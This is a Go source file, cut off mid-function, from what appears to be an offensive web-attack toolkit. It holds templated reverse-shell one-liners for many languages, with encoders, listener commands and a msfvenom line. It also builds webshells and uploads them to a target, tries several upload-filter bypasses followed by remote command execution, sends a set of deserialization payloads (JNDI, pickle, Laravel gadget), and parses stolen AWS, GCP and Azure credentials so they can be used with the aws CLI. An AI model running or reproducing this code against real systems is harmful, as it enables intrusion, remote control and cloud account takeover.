package main

import (
	"context"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"os/exec"
	"regexp"
	"strings"
	"time"
	"unicode/utf16"
)

// --- reverse shell ----------------------------------------------------------

type reverseShellTemplate struct {
	Name string
	Raw  string
}

var extraShellTemplates = []reverseShellTemplate{
	{"bash_tcp", "bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1"},
	{"sh_tcp", "sh -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1"},
	{"bash_tcp_alt", "bash -c 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1'"},
	{"nc_tcp", "nc -e /bin/sh {{LHOST}} {{LPORT}}"},
	{"nc_mkfifo_tcp", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{LHOST}} {{LPORT}} >/tmp/f"},
	{"python_tcp", "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{{LHOST}}\",{{LPORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"},
	{"php_tcp", "php -r '$sock=fsockopen(\"{{LHOST}}\",{{LPORT}});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"},
	{"perl_tcp", "perl -e 'use Socket;$i=\"{{LHOST}}\";$p={{LPORT}};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"},
	{"ruby_tcp", "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{{LHOST}}\",\"{{LPORT}}\");loop{c.gets.chomp;IO.popen($_.chomp,\"r+\"){|io|io.each_line{|l|begin;c.puts(l);rescue;end};}}'"},
	{"node_tcp", "node -e 'var net=require(\"net\"),cp=require(\"child_process\"),sh=cp.spawn(\"/bin/sh\",[]);var c=new net.Socket();c.connect({{LPORT}},\"{{LHOST}}\");c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);'"},
	{"powershell_tcp", "powershell -NoP -NonI -W Hidden -Command \"$c=New-Object System.Net.Sockets.TCPClient('{{LHOST}}',{{LPORT}});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\""},
	{"golang_tcp", "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"{{LHOST}}:{{LPORT}}\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/.aimy.go && go run /tmp/.aimy.go"},
	{"awk_tcp", "awk 'BEGIN {s=\"/inet/tcp/0/{{LHOST}}/{{LPORT}}\"; while(42) { do{ printf \"shell>\" |& s; if((s |& getline c)<=0) break; if(c==\"exit\") break; while((c |& getline)>0) print $0 |& s; close(c)}}'"},
	{"lua_tcp", "lua -e \"local s=require('socket').tcp(); s:connect('{{LHOST}}',{{LPORT}}); while true do local l,err=s:receive('*line'); if not l then break end; local p=io.popen(l,'r'); s:send(p:read('*a')); p:close() end\""},
	{"socat_tty", "socat TCP:{{LHOST}}:{{LPORT}} EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane"},
	{"busybox_tcp", "rm /tmp/f;mknod /tmp/f p;cat /tmp/f|/bin/sh -i 2>&1|nc {{LHOST}} {{LPORT}} >/tmp/f"},
}

var reShellHost = regexp.MustCompile(`^[A-Za-z0-9._:-]{1,253}$`)

func encodePowerShellCommand(cmd string) string {
	u := utf16.Encode([]rune(cmd))
	b := make([]byte, 0, len(u)*2)
	for _, r := range u {
		b = append(b, byte(r), byte(r>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func applyShellEncoding(cmd, encode string) string {
	switch encode {
	case "url":
		return url.QueryEscape(cmd)
	case "b64":
		return base64.StdEncoding.EncodeToString([]byte(cmd))
	case "ps_b64":
		return "powershell -NoP -NonI -EncodedCommand " + encodePowerShellCommand(cmd)
	default:
		return cmd
	}
}

func reverseShellRun(ctx context.Context, args callArgs) (any, error) {
	_ = ctx
	lhost := strings.TrimSpace(args.str("lhost", "LHOST"))
	if lhost == "" {
		lhost = "LHOST"
	}
	if !reShellHost.MatchString(lhost) {
		return nil, invalidArgs("lhost 格式无效")
	}
	lport := int(args.intv("lport", 4444))
	if lport < 1 || lport > 65535 {
		return nil, invalidArgs("lport 必须在 1-65535 之间")
	}
	encode := args.str("encode", "raw")
	if encode != "raw" && encode != "url" && encode != "b64" && encode != "ps_b64" {
		return nil, invalidArgs("encode 必须是 raw/url/b64/ps_b64")
	}
	port := fmt.Sprintf("%d", lport)
	var shells []map[string]any
	seen := map[string]bool{}
	add := func(name, raw string) {
		if seen[name] {
			return
		}
		seen[name] = true
		raw = strings.ReplaceAll(strings.ReplaceAll(raw, "{{LHOST}}", lhost), "{{LPORT}}", port)
		cmd := applyShellEncoding(raw, encode)
		shells = append(shells, map[string]any{
			"name": name, "command": cmd, "raw_command": raw, "encoding": encode,
		})
	}
	for _, t := range reverseShellTemplates {
		name := strings.ReplaceAll(strings.ReplaceAll(t.Name, "-", "_"), " ", "_")
		switch name {
		case "bash":
			name = "bash_tcp"
		case "sh":
			name = "sh_tcp"
		case "nc":
			name = "nc_tcp"
		case "nc_mkfifo":
			name = "nc_mkfifo_tcp"
		case "python3":
			name = "python_tcp"
		case "perl":
			name = "perl_tcp"
		case "php":
			name = "php_tcp"
		case "powershell":
			name = "powershell_tcp"
		case "awk":
			name = "awk_tcp"
		}
		add(name, t.Cmd)
	}
	for _, t := range extraShellTemplates {
		add(t.Name, t.Raw)
	}
	return map[string]any{
		"lhost":  lhost,
		"lport":  lport,
		"encode": encode,
		"shells": shells,
		"count":  len(shells),
		"listeners": []string{
			fmt.Sprintf("nc -lvnp %d", lport),
			fmt.Sprintf("rlwrap nc -lvnp %d", lport),
			fmt.Sprintf("socat TCP-LISTEN:%d,reuseaddr,fork -", lport),
		},
		"msfvenom": fmt.Sprintf("msfvenom -p linux/x64/shell_reverse_tcp LHOST=%s LPORT=%d -f elf -o shell.elf", lhost, lport),
	}, nil
}

// --- webshell ---------------------------------------------------------------

var webshellPaths = map[string][]string{
	"php_cmd":      {"/shell.php", "/uploads/shell.php", "/upload/shell.php"},
	"php_exec":     {"/shell.php", "/uploads/shell.php"},
	"php_b64":      {"/shell.php", "/uploads/shell.php"},
	"asp_cmd":      {"/shell.asp", "/uploads/shell.asp"},
	"aspx_cmd":     {"/shell.aspx", "/uploads/shell.aspx"},
	"jsp_cmd":      {"/shell.jsp", "/uploads/shell.jsp"},
	"python_flask": {"/shell.py", "/app.py"},
	"node_express": {"/shell.js", "/app.js"},
}

func generateWebshell(typeName, encode string) map[string]any {
	raw, ok := webshellTemplates[typeName]
	if !ok {
		typeName = "php_cmd"
		raw = webshellTemplates[typeName]
	}
	encoded := raw
	switch encode {
	case "b64":
		encoded = base64.StdEncoding.EncodeToString([]byte(raw))
	case "url":
		encoded = url.QueryEscape(raw)
	}
	return map[string]any{
		"type": typeName, "encode": encode, "code": raw, "raw_code": raw,
		"encoded": encoded, "paths": webshellPaths[typeName],
	}
}

var webshellFileNames = map[string]string{
	"php_cmd": "aimy_shell.php", "php_exec": "aimy_shell.php", "php_b64": "aimy_shell.php",
	"asp_cmd": "aimy_shell.asp", "aspx_cmd": "aimy_shell.aspx", "jsp_cmd": "aimy_shell.jsp",
	"python_flask": "aimy_shell.py", "node_express": "aimy_shell.js",
}

func webshellRun(ctx context.Context, args callArgs) (any, error) {
	typeName := args.str("type", "php_cmd")
	encode := args.str("encode", "raw")
	if _, ok := webshellTemplates[typeName]; !ok {
		return nil, invalidArgs("type 无效")
	}
	if encode != "raw" && encode != "b64" && encode != "url" {
		return nil, invalidArgs("encode 必须是 raw/b64/url")
	}
	gen := generateWebshell(typeName, encode)
	if !args.boolv("deploy") {
		return gen, nil
	}
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, invalidArgs("deploy 模式需要合法 url")
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	filename := webshellFileNames[typeName]
	if p := strings.TrimSpace(args.str("path", "")); p != "" {
		if strings.ContainsAny(p, "/\\") {
			filename = p[strings.LastIndexAny(p, "/\\")+1:]
		} else {
			filename = p
		}
	}
	if filename == "" {
		filename = webshellFileNames[typeName]
	}
	r := uploadMultipart(ctx, s, rawURL, "file", filename, "application/octet-stream", fmt.Sprint(gen["raw_code"]), nil)
	out := map[string]any{
		"type": typeName, "encode": encode, "deployed": respOK(r) && r.Status >= 200 && r.Status < 300,
		"status": statusOf(r), "preview": respPreview(r, 180), "upload_url": rawURL, "filename": filename,
		"shell_url": resolveUploadedURL(rawURL, respBody(r), filename), "code": gen["raw_code"],
	}
	return out, nil
}

// --- upload shell -----------------------------------------------------------

func resolveUploadedURL(baseURL, body, filename string) string {
	origin, _ := validateHTTPURL(baseURL)
	originStr := ""
	if origin != nil {
		originStr = origin.Scheme + "://" + origin.Host
	}
	// Prefer explicit JSON url/path values from the upload response.
	var obj map[string]any
	if jsonUnmarshalString(body, &obj) {
		var find func(any) string
		find = func(v any) string {
			m, ok := v.(map[string]any)
			if !ok {
				return ""
			}
			for _, key := range []string{"url", "path", "file", "location", "src"} {
				if s, ok := m[key].(string); ok && strings.Contains(s, filename) {
					return s
				}
			}
			for _, vv := range m {
				if s := find(vv); s != "" {
					return s
				}
			}
			return ""
		}
		if s := find(obj); s != "" {
			if strings.HasPrefix(s, "http://") || strings.HasPrefix(s, "https://") {
				return s
			}
			if strings.HasPrefix(s, "/") && originStr != "" {
				return originStr + s
			}
		}
	}
	reAbs := regexp.MustCompile(`https?://[^\s"'<>]+` + regexp.QuoteMeta(filename))
	if m := reAbs.FindString(body); m != "" {
		return m
	}
	for _, sub := range []string{"/uploads/", "/upload/", "/files/", "/media/"} {
		if strings.Contains(body, sub+filename) && originStr != "" {
			return originStr + sub + filename
		}
	}
	if originStr != "" {
		return originStr + "/uploads/" + filename
	}
	return ""
}

func uploadShellRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("upload-shell", rawURL)
	res["url"] = rawURL
	res["success"] = false
	res["technique"] = ""
	res["shell_url"] = ""
	res["attempts"] = []map[string]any{}
	res["notes"] = []string{}
	page := s.get(ctx, rawURL, nil)
	targetURL := strings.TrimSpace(args.str("action", ""))
	field := args.str("param", "file")
	extra := map[string]string{}
	if respOK(page) {
		for _, f := range extractHTMLForms(page.Text, rawURL) {
			if len(f.FileFields) > 0 {
				if targetURL == "" {
					targetURL = f.Action
				}
				field = f.FileFields[0]
				extra = f.Hidden
				break
			}
		}
	}
	if targetURL == "" {
		targetURL = rawURL
	}
	if _, err := validateHTTPURL(targetURL); err != nil {
		return nil, invalidArgs("上传端点无效")
	}
	marker := "AIMY_UPL_" + randomID(8)
	execCmd := strings.TrimSpace(args.str("exec_cmd", ""))
	if len(execCmd) > 512 || strings.ContainsAny(execCmd, "\r\n\x00") {
		return nil, invalidArgs("exec_cmd 过长或包含控制字符")
	}
	phpCode := fmt.Sprintf(`<?php echo "%s"; if(isset($_GET['c'])&&strpos($_GET['c'],'echo ')===0){echo substr($_GET['c'],5);} ?>`, marker)
	imagePhpCode := "GIF89a;" + phpCode
	type technique struct {
		name     string
		filename string
		content  string
		mime     string
	}
	techniques := []technique{
		{"plain", "aimy_shell_" + randomID(4) + ".php", phpCode, "application/x-php"},
		{"image_magic_php", "aimy_img_" + randomID(4) + ".php", imagePhpCode, "image/gif"},
		{"phtml", "aimy_shell_" + randomID(4) + ".phtml", imagePhpCode, "image/gif"},
		{"php5", "aimy_shell_" + randomID(4) + ".php5", imagePhpCode, "image/jpeg"},
		{"double_ext", "aimy_shell_" + randomID(4) + ".php.jpg", imagePhpCode, "image/jpeg"},
	}
	notes := res["notes"].([]string)
	for _, tc := range techniques {
		if ctx.Err() != nil {
			break
		}
		up := uploadMultipart(ctx, s, targetURL, field, tc.filename, tc.mime, tc.content, extra)
		entry := map[string]any{
			"technique": tc.name, "filename": tc.filename, "upload_status": statusOf(up),
			"upload_preview": respPreview(up, 120),
		}
		if !respOK(up) || up.Status < 200 || up.Status >= 300 {
			res["attempts"] = append(res["attempts"].([]map[string]any), entry)
			continue
		}
		shellURL := resolveUploadedURL(targetURL, up.Text, tc.filename)
		entry["shell_url"] = shellURL
		if shellURL == "" {
			res["attempts"] = append(res["attempts"].([]map[string]any), entry)
			continue
		}
		if _, perr := validateHTTPURL(shellURL); perr != nil {
			res["attempts"] = append(res["attempts"].([]map[string]any), entry)
			continue
		}
		access := s.get(ctx, shellURL, nil)
		markerFound := respOK(access) && strings.Contains(access.Text, marker)
		entry["access_status"] = statusOf(access)
		entry["marker_found"] = markerFound
		entry["access_preview"] = respPreview(access, 140)
		res["attempts"] = append(res["attempts"].([]map[string]any), entry)
		if !markerFound {
			continue
		}
		res["success"] = true
		res["vulnerable"] = true
		res["technique"] = tc.name
		res["shell_url"] = shellURL
		res["marker"] = marker
		res["upload_url"] = targetURL
		if execCmd != "" {
			u, uerr := buildURLParam(shellURL, "c", "echo "+execCmd)
			if uerr == nil {
				cr := s.get(ctx, u, nil)
				if respOK(cr) {
					cmdOut := strings.TrimSpace(cr.Text)
					if strings.Contains(cmdOut, marker) {
						cmdOut = strings.TrimSpace(strings.ReplaceAll(cmdOut, marker, ""))
					}
					res["command_output"] = sanitizePreview(cmdOut, 500)
					res["exec_cmd"] = execCmd
				}
			}
		}
		addFinding(res, findingSpec{
			Type: "upload_shell", Severity: "critical", Title: "上传绕过并成功执行 WebShell",
			URL: targetURL, Param: field, Payload: tc.filename,
			Evidence:        fmt.Sprintf("上传成功并通过 %s 访问到执行标记 %s（技术: %s）", shellURL, marker, tc.name),
			ConfidenceScore: 0.92,
			Details:         map[string]any{"shell_url": shellURL, "technique": tc.name},
		})
		break
	}
	if !res["success"].(bool) {
		notes = append(notes, fmt.Sprintf("所有上传技术均未验证到执行标记（attempts=%d）", len(res["attempts"].([]map[string]any))))
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	res["notes"] = notes
	return finishResult(res), nil
}

// --- deserialization weaponizer --------------------------------------------

func deserWeaponizeRun(ctx context.Context, args callArgs) (any, error) {
	rawURL := strings.TrimSpace(args.str("url", ""))
	if rawURL != "" {
		if _, err := validateHTTPURL(rawURL); err != nil {
			return nil, err
		}
	}
	param := strings.TrimSpace(args.str("param", ""))
	javaBase := base64.StdEncoding.EncodeToString(javaSerializedPayload())
	pickle := base64.StdEncoding.EncodeToString([]byte("cos\nsystem\n(S'id'\ntR."))
	phpGadget := `O:40:"Illuminate\Broadcasting\PendingBroadcast":2:{s:9:"*events";O:25:"Illuminate\Bus\Dispatcher":1:{s:16:"*handlerResolver";s:2:"id";}s:8:"*event";s:6:"dummy";}`
	payloads := []map[string]any{
		{"name": "php_stdclass", "language": "php", "payload": `O:8:"stdClass":0:{}`},
		{"name": "php_exec_popen", "language": "php", "payload": `O:18:"PHPExecPopen":1:{s:4:"cmd";s:2:"id";}`},
		{"name": "php_laravel_rce", "language": "php", "payload": phpGadget},
		{"name": "php_phar_serialized", "language": "php", "payload": `a:2:{s:4:"type";s:7:"Dummy__";s:8:"metadata";O:8:"stdClass":0:{}}`},
		{"name": "java_serialized_base64", "language": "java", "payload": javaBase, "encoding": "base64", "raw_hex": "aced0005"},
		{"name": "java_urldns_base64", "language": "java", "payload": base64.StdEncoding.EncodeToString([]byte("\xac\xed\x00\x05\x73\x72\x00\x0cjava.net.URL\x96\x25\x37\x36\x1a\xfc\xe4\x72\x03\x00\x071\x00\x08hashCode")), "encoding": "base64", "note": "URLDNS 探测链"},
		{"name": "java_jndi_ldap", "language": "java", "payload": `${jndi:ldap://127.0.0.1:1389/basic/Command/Base64/Y2FsYyBpZA==}`},
		{"name": "python_pickle_base64", "language": "python", "payload": pickle, "encoding": "base64", "raw": "cos\\nsystem\\n(S'id'\\ntR."},
		{"name": "yaml_python_object", "language": "yaml", "payload": `!!python/object/apply:os.system ["id"]`},
		{"name": "yaml_script_engine", "language": "yaml", "payload": `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1/"]]]]`},
		{"name": "node_proto_pollution", "language": "json", "payload": `{"__proto__":{"polluted":"yes"}}`},
		{"name": "json_constructor_proto", "language": "json", "payload": `{"constructor":{"prototype":{"polluted":"yes"}}}`},
		{"name": "ruby_marshal", "language": "ruby", "payload": `BAhJIhJhaW15X3Byb2JlBjoGRVQ=`},
		{"name": ".net_typeconfusion", "language": "dotnet", "payload": `AAEAAAD/////AQAAAAAAAAAMAgAAAEtTeXN0ZW0sIFZlcnNpb249NC4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj1iNzdhNWM1NjE5MzRlMDg5`},
	}
	res := newResult("deser-weaponize", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["payload_count"] = len(payloads)
	res["payloads"] = payloads
	res["tests"] = []map[string]any{}
	if rawURL == "" {
		res["notes"] = []string{"未提供 url，仅生成反序列化载荷集合"}
		return finishResult(res), nil
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	base := s.get(ctx, rawURL, nil)
	if !respOK(base) {
		base = s.postForm(ctx, rawURL, map[string]string{"test": "1"}, nil)
	}
	errors := cachedCompiled("deser_errors", func() []namedRegex { return compiledNamed(namedPatternsFromStrings(deserErrorPatterns)) })
	basePat, baseHit := matchNamed(errors, respBody(base))
	_ = basePat
	for i, p := range payloads {
		if i >= 8 || ctx.Err() != nil {
			break
		}
		body := fmt.Sprint(p["payload"])
		var r *httpResult
		if param != "" {
			r = sendProbe(ctx, s, rawURL, param, body, true, nil)
		} else {
			r = s.request(ctx, rawURL, reqOpts{
				Method:  http.MethodPost,
				RawBody: []byte(body),
				Headers: map[string]string{"Content-Type": "application/octet-stream"},
			})
		}
		matched := false
		evidence := ""
		if respOK(r) {
			if label, ok := matchNamed(errors, respBody(r)); ok && (!baseHit || label != basePat) {
				matched = true
				evidence = "响应命中反序列化错误特征: " + label
			} else if base != nil && base.Status < 500 && r.Status == 500 {
				matched = true
				evidence = "畸形载荷触发 HTTP 500"
			}
		}
		entry := map[string]any{"name": p["name"], "status": statusOf(r), "matched": matched, "preview": respPreview(r, 120)}
		res["tests"] = append(res["tests"].([]map[string]any), entry)
		if matched {
			addFinding(res, findingSpec{
				Type: "deserialization", Severity: "high", Title: "反序列化载荷触发异常/错误特征",
				URL: rawURL, Param: param, Payload: sanitizePreview(body, 120), Evidence: evidence,
				ConfidenceScore: 0.72,
				Details:         map[string]any{"payload_name": p["name"]},
			})
			break
		}
	}
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- cloud credentials ------------------------------------------------------

func maskSecret(s string) string {
	if s == "" {
		return ""
	}
	if len(s) <= 6 {
		return strings.Repeat("*", len(s))
	}
	return s[:4] + "****" + s[len(s)-2:]
}

var reAWSKey = regexp.MustCompile(`AKIA[0-9A-Z]{16}`)

func parseCloudCredentials(text, hint string) map[string]any {
	aws := map[string]string{}
	for _, pair := range [][2]string{
		{"access_key_id", `(?i)(?:AccessKeyId|AWS_ACCESS_KEY_ID)\s*[:=]\s*['"]?([A-Z0-9]{16,32})['"]?`},
		{"secret_access_key", `(?i)(?:SecretAccessKey|AWS_SECRET_ACCESS_KEY)\s*[:=]\s*['"]?([A-Za-z0-9/+=]{20,64})['"]?`},
		{"session_token", `(?i)(?:SessionToken|AWS_SESSION_TOKEN)\s*[:=]\s*['"]?([A-Za-z0-9/+=._-]{16,2048})['"]?`},
		{"region", `(?i)(?:Region|AWS_DEFAULT_REGION|AWS_REGION)\s*[:=]\s*['"]?([a-z0-9-]{2,32})['"]?`},
	} {
		if m := regexp.MustCompile(pair[1]).FindStringSubmatch(text); len(m) > 1 {
			aws[pair[0]] = m[1]
		}
	}
	if _, ok := aws["access_key_id"]; !ok {
		if m := reAWSKey.FindString(text); m != "" {
			aws["access_key_id"] = m
		}
	}
	if m := regexp.MustCompile(`arn:aws:iam::\d+:role/\S+`).FindString(text); m != "" {
		aws["role_arn"] = m
	}
	gcp := map[string]string{}
	if m := regexp.MustCompile(`(?i)access_token[\s:=]+['"]?([^\s'",;]+)`).FindStringSubmatch(text); len(m) > 1 {
		gcp["access_token"] = m[1]
	}
	if m := regexp.MustCompile(`(?i)project[_\s]?id[\s:=]+['"]?([^\s'",;]+)`).FindStringSubmatch(text); len(m) > 1 {
		gcp["project_id"] = m[1]
	}
	azure := map[string]string{}
	if m := regexp.MustCompile(`(?i)access_token[\s:=]+['"]?([^\s'",;]+)`).FindStringSubmatch(text); len(m) > 1 {
		azure["access_token"] = m[1]
	}
	if m := regexp.MustCompile(`(?i)tenant[_\s]?id[\s:=]+['"]?([^\s'",;]+)`).FindStringSubmatch(text); len(m) > 1 {
		azure["tenant_id"] = m[1]
	}
	if m := regexp.MustCompile(`(?i)client[_\s]?secret[\s:=]+['"]?([^\s'",;]+)`).FindStringSubmatch(text); len(m) > 1 {
		azure["client_secret"] = m[1]
	}
	if m := regexp.MustCompile(`(?i)client[_\s]?id[\s:=]+['"]?([0-9a-f-]{36})`).FindStringSubmatch(text); len(m) > 1 {
		azure["client_id"] = m[1]
	}
	generic := map[string]any{}
	for _, pair := range [][2]string{
		{"s3_buckets", `[A-Za-z0-9._-]+\.s3(?:[.-][a-z0-9-]+)?\.amazonaws\.com`},
		{"arns", `arn:aws:[a-z0-9-]+:[a-z0-9-]*:\d*:[^\s"'<>]+`},
		{"instance_ids", `\bi-[0-9a-f]{8,17}\b`},
		{"ami_ids", `\bami-[0-9a-f]{8,17}\b`},
		{"gcp_projects", `[a-z][a-z0-9-]{4,28}[a-z0-9]`},
	} {
		ms := regexp.MustCompile(pair[1]).FindAllString(text, 12)
		if pair[0] == "gcp_projects" {
			ms = nil
		}
		if len(ms) > 0 {
			generic[pair[0]] = dedupeStrings(ms)
		}
	}
	if m := regexp.MustCompile(`(?i)bearer\s+([A-Za-z0-9._~+/=-]{16,4096})`).FindStringSubmatch(text); len(m) > 1 {
		generic["bearer_token"] = maskSecret(m[1])
	}
	maskMap := func(m map[string]string) map[string]string {
		out := map[string]string{}
		for k, v := range m {
			if strings.Contains(k, "secret") || strings.Contains(k, "token") || strings.Contains(k, "key") {
				out[k] = maskSecret(v)
			} else {
				out[k] = v
			}
		}
		return out
	}
	provider := strings.ToLower(strings.TrimSpace(hint))
	if provider == "" {
		switch {
		case len(aws) > 0:
			provider = "aws"
		case len(gcp) > 0 && (strings.Contains(text, "project_id") || strings.Contains(text, "access_token")):
			provider = "gcp"
		case len(azure) > 0 && strings.Contains(text, "tenant"):
			provider = "azure"
		}
	}
	return map[string]any{
		"provider": provider, "aws": maskMap(aws), "gcp": maskMap(gcp), "azure": maskMap(azure),
		"identifiers":     generic,
		"has_credentials": len(aws) > 0 || len(gcp) > 0 || len(azure) > 0,
	}
}

func cloudPwnRun(ctx context.Context, args callArgs) (any, error) {
	rawText := args.str("raw", "")
	if f := strings.TrimSpace(args.str("file", "")); f != "" {
		data, err := readSafeFile(f, 1<<20)
		if err != nil {
			return nil, err
		}
		rawText += "\n" + string(data)
	}
	if strings.TrimSpace(rawText) == "" {
		return nil, invalidArgs("需要 raw 凭据文本或 file 文件")
	}
	if len(rawText) > 1<<20 {
		return nil, invalidArgs("凭据文本过大")
	}
	cloudHint := strings.ToLower(strings.TrimSpace(args.str("cloud", "")))
	parsed := parseCloudCredentials(rawText, cloudHint)
	res := newResult("cloud-pwn", "cloud-credentials")
	res["provider"] = parsed["provider"]
	res["parsed"] = parsed["has_credentials"]
	res["credentials_masked"] = map[string]any{"aws": parsed["aws"], "gcp": parsed["gcp"], "azure": parsed["azure"]}
	res["identifiers"] = parsed["identifiers"]
	res["actions"] = []map[string]any{}
	res["checks"] = []string{}
	provider, _ := parsed["provider"].(string)
	if parsed["has_credentials"].(bool) {
		sev := "high"
		score := 0.78
		if strings.Contains(rawText, "AKIA") || strings.Contains(rawText, "secret_access_key") || strings.Contains(rawText, "client_secret") {
			sev = "critical"
			score = 0.88
		}
		addFinding(res, findingSpec{
			Type: "cloud_credentials", Severity: sev, Title: fmt.Sprintf("云凭据泄露（%s）", firstNonEmpty(provider, "unknown")),
			URL: "cloud-credentials", Evidence: "输入文本中解析到云平台访问凭据（已脱敏展示）",
			ConfidenceScore: score,
			Details:         map[string]any{"provider": provider},
		})
	}
	awsCreds, _ := parsed["aws"].(map[string]string)
	switch provider {
	case "aws":
		res["checks"] = []string{"sts.get-caller-identity", "iam.list-roles", "iam.list-users", "s3.ls", "ec2.describe-instances", "lambda.list-functions"}
		if len(awsCreds) >= 2 {
			if path, lookErr := exec.LookPath("aws"); lookErr == nil {
				cctx, cancel := context.WithTimeout(ctx, 6*time.Second)
				defer cancel()
				cmd := exec.CommandContext(cctx, path, "sts", "get-caller-identity", "--output", "json")
				env := []string{}
				if v := awsCreds["access_key_id"]; v != "" {
					// env only carries plaintext, re-extract unmasked would be needed; parsed values are masked,
					// so reparse raw for the CLI invocation.
					_ = v
					env = append(env, "AWS_ACCESS_KEY_ID="+plainAWSCred(rawText, "access_key_id"))
				}
				if v := plainAWSCred(rawText, "secret_access_key"); v != "" {
					env = append(env, "AWS_SECRET_ACCESS_KEY="+v)
				}
				if v := plainAWSCred(rawText, "session_token"); v != "" {
					env = append(env, "AWS_SESSION_TOKEN="+v)
				}
				if v := awsCreds["region"]; v != "" {
					env = append(env, "AWS_DEFAULT_REGION="+v)
				}
				cmd.Env = append(cmd.Environ(), env...)
				out, rerr := cmd.CombinedOutput()
				entry := map[string]any{"check": "sts_get_caller_identity", "success": rerr == nil, "output": sanitizePreview(string(out), 500)}
				if rerr != nil {
					entry["error"] = compileError(rerr)
				}
				res["actions"] = append(res["actions"].([]map[string]any), entry)
			} else {
				res["notes"] = []string{"未找到 aws CLI，仅完成凭据解析"}
			}
		}
	case "gcp":
		res["checks"] = []string{"oauth2.tokeninfo", "compute.instances.list", "storage.buckets.list"}
		if _, ok := parsed["gcp"].(map[string]string)["access_token"]; !ok && parsed["has_credentials"].(bool) {
			res["notes"] = []string{"GCP 凭据未包含 access_token"}
		}
	case "azure":
		res["checks"] = []string{"graph.users.list", "arm.subscriptions.list", "kv.secrets.list"}
	case "":
		res["notes"] = []string{"未识别出受支持的云平台凭据"}
	}
	return finishResult(res), nil
}

func plainAWSCred(text, field string) string {
	pat := `(?i)(?:AccessKeyId|AWS_ACCESS_KEY_ID)\s*[:=]\s*['"]?([A-Z0-9]{16,32})['"]?`
	switch field {
	case "secret_access_key":
		pat = `(?i)(?:SecretAccessKey|AWS_SECRET_ACCESS_KEY)\s*[:=]\s*['"]?([A-Za-z0-9/+=]{20,64})['"]?`
	case "session_token":
		pat = `(?i)(?:SessionToken|AWS_SESSION_TOKEN)\s*[:=]\s*['"]?([A-Za-z0-9/+=._-]{16,2048})['"]?`
	}
	if m := regexp.MustCompile(pat).FindStringSubmatch(text); len(m) > 1 {
		return m[1]
	}
	return ""
}

// --- fuzz -------------------------------------------------------------------

func fuzzTestPayloads(ctx context.Context, s *httpSession, rawURL, param string, payloads []string) (map[string]any, error) {
	base := sendProbe(ctx, s, rawURL, param, "1", false, nil)
	if base == nil || base.Err != nil {
		if base == nil {
			base = &httpResult{}
		}
	}
	baseDur := durationOf(base)
	results := make([]map[string]any, 0, len(payloads))
	interestingCount := 0
	for _, payload := range payloads {
		if ctx.Err() != nil {
			break
		}
		r := sendProbe(ctx, s, rawURL, param, payload, false, nil)
		if r == nil {
			continue
		}
		status := statusOf(r)
		size := len(r.Body)
		dur := durationOf(r)
		ratio := 0.0
		if len(base.Body) > 0 {
			ratio = float64(size) / float64(len(base.Body))
		}
		similarity := bodySimilarity(base.Text, r.Text)
		reflected := !strings.Contains(base.Text, payload) && (strings.Contains(r.Text, payload) || reflected(r.Text, payload))
		interesting := false
		reasons := []string{}
		if r.Err == nil && status >= 500 && (base.Status < 500 || true) {
			interesting = true
			reasons = append(reasons, "5xx")
		}
		if r.Err == nil && status != base.Status && (status == 403 || status == 429) {
			interesting = true
			reasons = append(reasons, "状态码变化")
		}
		if r.Err == nil && absInt(size-len(base.Body)) > 80 && (ratio > 1.5 || ratio < 0.5) {
			interesting = true
			reasons = append(reasons, "响应体大小显著变化")
		}
		if r.Err == nil && baseDur > 0 && dur > baseDur*3 && dur > 500*time.Millisecond {
			interesting = true
			reasons = append(reasons, "响应耗时显著增加")
		}
		if reflected && r.Err == nil {
			interesting = true
			reasons = append(reasons, "载荷被反射")
		}
		if interesting {
			interestingCount++
		}
		results = append(results, map[string]any{
			"payload": sanitizePreview(payload, 160), "status": status, "size": size,
			"length_delta": size - len(base.Body), "size_ratio": roundFloat(ratio, 2),
			"time_seconds": roundFloat(dur.Seconds(), 3), "similarity": roundFloat(similarity, 3),
			"reflected": reflected, "interesting": interesting, "reasons": reasons,
			"preview": respPreview(r, 100), "error": compileError(r.Err),
		})
	}
	return map[string]any{
